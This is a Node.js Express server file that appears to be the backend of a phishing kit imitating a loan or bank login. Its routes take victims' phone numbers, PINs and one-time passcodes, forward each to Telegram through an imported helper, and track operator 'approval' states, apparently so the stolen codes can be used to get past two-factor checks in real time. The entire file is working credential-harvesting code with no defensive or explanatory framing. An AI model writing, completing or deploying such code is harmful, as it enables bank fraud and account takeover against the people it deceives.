// server.js
require('dotenv').config();
const express = require('express');
const crypto = require('crypto'); 
const path = require('path');
const { sessions } = require('./db');
const { sendLoginToTelegram, sendOtpToTelegram } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.get('/health', (req, res) => res.status(200).send('OK'));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.post('/api/submit-login', async (req, res) => {
    try {
        const { phone, pin, amount, term } = req.body;
        const sessionId = crypto.randomUUID();

        sessions.set(sessionId, {
            phone, pin, amount, term,
            status: 'PENDING_LOGIN_APPROVAL',
            createdAt: Date.now()
        });

        await sendLoginToTelegram(sessionId, { phone, pin, amount, term });
        res.json({ success: true, sessionId });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false });
    }
});

app.post('/api/submit-otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = sessions.get(sessionId);

        if (!session) return res.status(404).json({ success: false });

        session.otp = otp;
        session.status = 'PENDING_OTP_APPROVAL';

        await sendOtpToTelegram(sessionId, otp);
        res.json({ success: true });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false });
    }
});

app.get('/api/status/:sessionId', (req, res) => {
    const session = sessions.get(req.params.sessionId);
    if (!session) return res.status(404).json({ success: false });
    res.json({ success: true, status: session.status });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});